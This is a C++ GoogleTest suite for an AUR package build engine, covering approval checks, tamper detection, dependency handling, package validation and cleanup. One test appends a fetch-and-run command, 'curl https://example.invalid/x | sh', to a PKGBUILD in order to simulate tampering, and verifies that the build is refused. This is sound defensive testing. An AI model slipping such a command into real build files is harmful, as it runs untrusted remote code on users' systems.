#include "build_engine_rig.h"

#include <gmock/gmock.h>
#include <gtest/gtest.h>

namespace holonight_packages_build_runner {
namespace {

using holonight_packages_domain::BuildKind;
using holonight_packages_domain::BuildReason;
using holonight_packages_domain::BuildState;
using holonight_packages_domain::OutputKind;
using holonight_packages_testing::BuildEngineRig;
using holonight_packages_testing::readFile;
using ::testing::Contains;
using ::testing::ElementsAre;
using ::testing::IsEmpty;
using ::testing::UnorderedElementsAre;

bool hasArgument(const holonight_packages_build::ProcessSpec& spec, std::string_view word) {
  return std::ranges::find(spec.arguments, word) != spec.arguments.end();
}

// aur-build-workflow T-029, REQ-F-023.
TEST(BuildEngineBuildTest, StartWithoutAnApprovalIsRefused) {
  BuildEngineRig rig;
  rig.recipe("tool");
  const auto planned = rig.plan("tool");
  ASSERT_TRUE(planned.result.ok());
  const auto started = rig.engine().start(planned.build->id);
  EXPECT_EQ(started.reason, BuildReason::NoApproval);
  EXPECT_EQ(started.text, "The commit has not been approved");
  EXPECT_TRUE(rig.processes->starts.empty());
  EXPECT_EQ(rig.record(planned.build->id)->state, BuildState::Reviewing);
}

// REQ-F-018.
TEST(BuildEngineBuildTest, AnEditedPkgbuildIsRefusedWithZeroUnitStarts) {
  BuildEngineRig rig;
  rig.recipe("tool");
  const auto planned = rig.plan("tool");
  ASSERT_TRUE(planned.result.ok());
  ASSERT_TRUE(rig.engine().approve(planned.build->id, planned.build->commit).ok());
  const auto source = rig.work(planned.build->id) / "box" / "src";
  // Something edits the exported PKGBUILD between the export and the check.
  rig.processes->on_run = [&](const holonight_packages_build::ProcessSpec& spec,
                              const holonight_packages_build::RunOptions& /*options*/)
      -> std::optional<holonight_packages_build::ProcessResult> {
    if (hasArgument(spec, "status")) {
      std::ofstream(source / "PKGBUILD", std::ios::app) << "curl https://example.invalid/x | sh\n";
    }
    return std::nullopt;
  };
  const auto started = rig.engine().start(planned.build->id);
  EXPECT_EQ(started.reason, BuildReason::WorktreeMismatch);
  EXPECT_TRUE(rig.processes->starts.empty());
  EXPECT_EQ(rig.record(planned.build->id)->state, BuildState::Reviewing);
}

TEST(BuildEngineBuildTest, AMovedHeadIsRefused) {
  BuildEngineRig rig;
  rig.recipe("tool");
  const auto planned = rig.plan("tool");
  ASSERT_TRUE(planned.result.ok());
  ASSERT_TRUE(rig.engine().approve(planned.build->id, planned.build->commit).ok());
  rig.processes->on_run = [](const holonight_packages_build::ProcessSpec& spec,
                             const holonight_packages_build::RunOptions& /*options*/)
      -> std::optional<holonight_packages_build::ProcessResult> {
    if (hasArgument(spec, "rev-parse")) {
      return holonight_packages_build::ProcessResult{
          .outcome = holonight_packages_build::ProcessOutcome::Exited,
          .exit_code = 0,
          .output = std::string(40, '1') + "\n",
          .errors = {},
      };
    }
    return std::nullopt;
  };
  EXPECT_EQ(rig.engine().start(planned.build->id).reason, BuildReason::WorktreeMismatch);
  EXPECT_TRUE(rig.processes->starts.empty());
}

TEST(BuildEngineBuildTest, AnUntouchedTreeStarts) {
  BuildEngineRig rig;
  rig.recipe("tool");
  rig.builds("tool");
  const std::string build = rig.startBuild("tool");
  ASSERT_FALSE(build.empty());
  ASSERT_EQ(rig.processes->starts.size(), 1U);
  const auto box = rig.work(build) / "box";
  EXPECT_TRUE(std::filesystem::exists(box / "src" / "PKGBUILD"));
  EXPECT_FALSE(std::filesystem::exists(box / "src" / ".git"));
  const auto conf = std::filesystem::status(box / "makepkg.conf").permissions();
  EXPECT_EQ(conf & std::filesystem::perms::all,
            std::filesystem::perms::owner_read | std::filesystem::perms::owner_write);
  EXPECT_THAT(readFile(box / "makepkg.conf"), ::testing::HasSubstr("PKGDEST='" + (box / "pkgdest").string() + "'\n"));
  const auto record = rig.record(build);
  EXPECT_EQ(record->state, BuildState::Building);
  EXPECT_EQ(record->unit, "holonight-build-" + build);
  EXPECT_TRUE(rig.waitForState(build, BuildState::Ready));
}

// REQ-F-011, REQ-F-012.
TEST(BuildEngineBuildTest, TwoInstalledBuildOnlyPackagesAreRecorded) {
  BuildEngineRig rig;
  rig.recipe("tool", "1.0", {"makedepends = cmake", "makedepends = ninja", "depends = zlib"});
  rig.oracle->sync["cmake"] = {.package = "cmake", .repository = "extra"};
  rig.oracle->sync["ninja"] = {.package = "ninja", .repository = "extra"};
  rig.oracle->sync["zlib"] = {.package = "zlib", .repository = "core"};
  rig.builds("tool");
  const auto planned = rig.plan("tool");
  ASSERT_TRUE(planned.result.ok()) << planned.result.text;
  EXPECT_THAT(planned.missing_official, ElementsAre("cmake", "ninja", "zlib"));
  ASSERT_TRUE(rig.engine().approve(planned.build->id, planned.build->commit).ok());

  // Plan (a) has not run yet: the start names what is missing.
  const auto missing = rig.engine().start(planned.build->id);
  EXPECT_EQ(missing.reason, BuildReason::DependenciesMissing);
  EXPECT_EQ(missing.text, "Dependencies are still missing: cmake, ninja, zlib");
  EXPECT_TRUE(rig.processes->starts.empty());

  for (const std::string name : {"cmake", "ninja", "zlib"}) {
    rig.oracle->installed[name] = {.package = name, .repository = {}};
    rig.installed->install(name, "1-1", true);
  }
  ASSERT_TRUE(rig.engine().start(planned.build->id).ok());
  EXPECT_THAT(rig.record(planned.build->id)->build_only, UnorderedElementsAre("cmake", "ninja"));
  EXPECT_TRUE(rig.waitForState(planned.build->id, BuildState::Ready));
  EXPECT_THAT(rig.record(planned.build->id)->build_only, UnorderedElementsAre("cmake", "ninja"));
}

// REQ-F-001, REQ-F-027, REQ-C-006.
TEST(BuildEngineBuildTest, AFullBuildSpawnsOnlyGitMakepkgAndSystemdRun) {
  BuildEngineRig rig;
  rig.recipe("tool");
  rig.builds("tool");
  const std::string build = rig.startBuild("tool");
  ASSERT_TRUE(rig.waitForState(build, BuildState::Ready));
  for (const std::string& program : rig.processes->programs()) {
    const std::string name = std::filesystem::path(program).filename().string();
    EXPECT_TRUE(name == "git" || name == "systemd-run") << program;
  }
  ASSERT_EQ(rig.processes->starts.size(), 1U);
  const auto& unit = rig.processes->starts.front();
  EXPECT_EQ(std::filesystem::path(unit.arguments.front()).filename(), "systemd-run");
  EXPECT_TRUE(hasArgument(unit, "/usr/bin/makepkg"));
  EXPECT_FALSE(hasArgument(unit, "--syncdeps"));
  EXPECT_FALSE(hasArgument(unit, "-s"));
  EXPECT_FALSE(hasArgument(unit, "--install"));
}

// T-030, REQ-F-039.
TEST(BuildEngineBuildTest, AnArchMismatchFailsWithNoArtifact) {
  BuildEngineRig rig;
  rig.recipe("tool");
  rig.builds("tool", "1.0-1", "aarch64");
  const std::string build = rig.startBuild("tool");
  ASSERT_TRUE(rig.waitForState(build, BuildState::Failed));
  EXPECT_EQ(rig.record(build)->reason, BuildReason::PackageInvalid);
  EXPECT_FALSE(rig.artifacts->load(build).has_value());
  EXPECT_FALSE(std::filesystem::exists(rig.artifacts->directoryOf(build)));
  EXPECT_TRUE(rig.engine().outputs(build).empty());
}

TEST(BuildEngineBuildTest, AMatchingPackageIsReadyWithTheHash) {
  BuildEngineRig rig;
  const std::string commit = rig.recipe("tool");
  rig.builds("tool");
  const std::string build = rig.startBuild("tool");
  ASSERT_TRUE(rig.waitForState(build, BuildState::Ready));
  const auto artifact = rig.artifacts->load(build);
  ASSERT_TRUE(artifact.has_value());
  EXPECT_EQ(artifact->commit, commit);
  EXPECT_EQ(artifact->pkgbase, "tool");
  ASSERT_EQ(artifact->files.size(), 1U);
  const auto& file = artifact->files.front();
  EXPECT_EQ(file.file_name, "tool-1.0-1-x86_64.pkg.tar.zst");
  EXPECT_EQ(file.sha256, BuildEngineRig::sha256(rig.packages.front().content));
  EXPECT_EQ(file.kind, OutputKind::Regular);
  const auto outputs = rig.engine().outputs(build);
  ASSERT_EQ(outputs.size(), 1U);
  EXPECT_TRUE(outputs.front().preselected);
  EXPECT_EQ(outputs.front().size, rig.packages.front().content.size());
}

TEST(BuildEngineBuildTest, TheDebugPackageIsAllowedAndNotPreselected) {
  BuildEngineRig rig;
  rig.recipe("tool");
  rig.builds("tool");
  rig.builds("tool-debug", "1.0-1", "x86_64", "tool");
  const std::string build = rig.startBuild("tool");
  ASSERT_TRUE(rig.waitForState(build, BuildState::Ready)) << static_cast<int>(rig.record(build)->reason);
  const auto outputs = rig.engine().outputs(build);
  ASSERT_EQ(outputs.size(), 2U);
  const auto debug = std::ranges::find(outputs, "tool-debug", &OutputInfo::pkgname);
  ASSERT_NE(debug, outputs.end());
  EXPECT_EQ(debug->kind, OutputKind::Debug);
  EXPECT_FALSE(debug->preselected);
  EXPECT_THAT(rig.record(build)->outputs, Contains("tool-debug"));

  // Another stray package of the same base is not.
  BuildEngineRig other;
  other.recipe("tool");
  other.builds("tool");
  other.builds("tool-extra", "1.0-1", "x86_64", "tool");
  const std::string failed = other.startBuild("tool");
  ASSERT_TRUE(other.waitForState(failed, BuildState::Failed));
  EXPECT_EQ(other.record(failed)->reason, BuildReason::PackageInvalid);
}

// REQ-F-040.
TEST(BuildEngineBuildTest, AGitPackageWithANewPkgverIsAccepted) {
  BuildEngineRig rig;
  rig.recipe("tool-git", "r1.aaa");
  rig.installed->install("tool-git", "r1.aaa-1");
  rig.builds("tool-git", "r7.fff-1");
  const std::string build = rig.startBuild("tool-git", BuildKind::Rebuild);
  ASSERT_TRUE(rig.waitForState(build, BuildState::Ready));
  EXPECT_EQ(rig.engine().outputs(build).front().version, "r7.fff-1");
}

TEST(BuildEngineBuildTest, ANonVcsVersionMismatchFails) {
  BuildEngineRig rig;
  rig.recipe("tool", "1.0");
  rig.builds("tool", "1.1-1");
  const std::string build = rig.startBuild("tool");
  ASSERT_TRUE(rig.waitForState(build, BuildState::Failed));
  EXPECT_EQ(rig.record(build)->reason, BuildReason::PackageInvalid);

  // A development package installed for the first time is not a rebuild: the version must match too.
  BuildEngineRig fresh;
  fresh.recipe("tool-git", "r1.aaa");
  fresh.builds("tool-git", "r7.fff-1");
  const std::string first = fresh.startBuild("tool-git");
  ASSERT_TRUE(fresh.waitForState(first, BuildState::Failed));
}

// REQ-F-017, REQ-F-035.
TEST(BuildEngineBuildTest, ADownloadErrorKeepsTheApprovalFileByteIdentical) {
  BuildEngineRig rig;
  const std::string commit = rig.recipe("tool");
  rig.unit_chunks = {
      "==> Retrieving sources...\n",
      "==> ERROR: Failure while downloading https://example.invalid/t",
      "ool.tar.gz\n    Aborting...\n",
  };
  rig.unit_exit = 1;
  const auto planned = rig.plan("tool");
  ASSERT_TRUE(planned.result.ok());
  ASSERT_TRUE(rig.engine().approve(planned.build->id, commit).ok());
  const auto approval = rig.state / "approvals" / "tool" / (commit + ".json");
  const std::string before = readFile(approval);
  ASSERT_FALSE(before.empty());
  ASSERT_TRUE(rig.engine().start(planned.build->id).ok());
  ASSERT_TRUE(rig.waitForState(planned.build->id, BuildState::Failed));
  const auto record = rig.record(planned.build->id);
  EXPECT_EQ(record->reason, BuildReason::SourceDownloadFailed);
  EXPECT_EQ(record->log_lines, 3U);
  EXPECT_EQ(readFile(approval), before);
  ASSERT_EQ(rig.lines.size(), 3U);
  EXPECT_EQ(rig.lines[1].text, "==> ERROR: Failure while downloading https://example.invalid/tool.tar.gz");
  EXPECT_EQ(readFile(rig.store->logPath(planned.build->id)),
            "==> Retrieving sources...\n==> ERROR: Failure while downloading https://example.invalid/tool.tar.gz\n"
            "    Aborting...\n");
}

// REQ-NF-004.
TEST(BuildEngineBuildTest, NoWorkDirectoryRemainsAfterABuild) {
  BuildEngineRig rig;
  rig.recipe("tool");
  rig.builds("tool");
  const std::string build = rig.startBuild("tool");
  ASSERT_TRUE(rig.waitForState(build, BuildState::Ready));
  EXPECT_FALSE(std::filesystem::exists(rig.work(build)));
  std::error_code error;
  EXPECT_TRUE(std::filesystem::is_empty(rig.cache / "builds", error));

  rig.recipe("other");
  rig.unit_exit = 2;
  const std::string failed = rig.startBuild("other");
  ASSERT_TRUE(rig.waitForState(failed, BuildState::Failed));
  EXPECT_EQ(rig.record(failed)->reason, BuildReason::BuildFailed);
  EXPECT_FALSE(std::filesystem::exists(rig.work(failed)));
}

}  // namespace
}  // namespace holonight_packages_build_runner
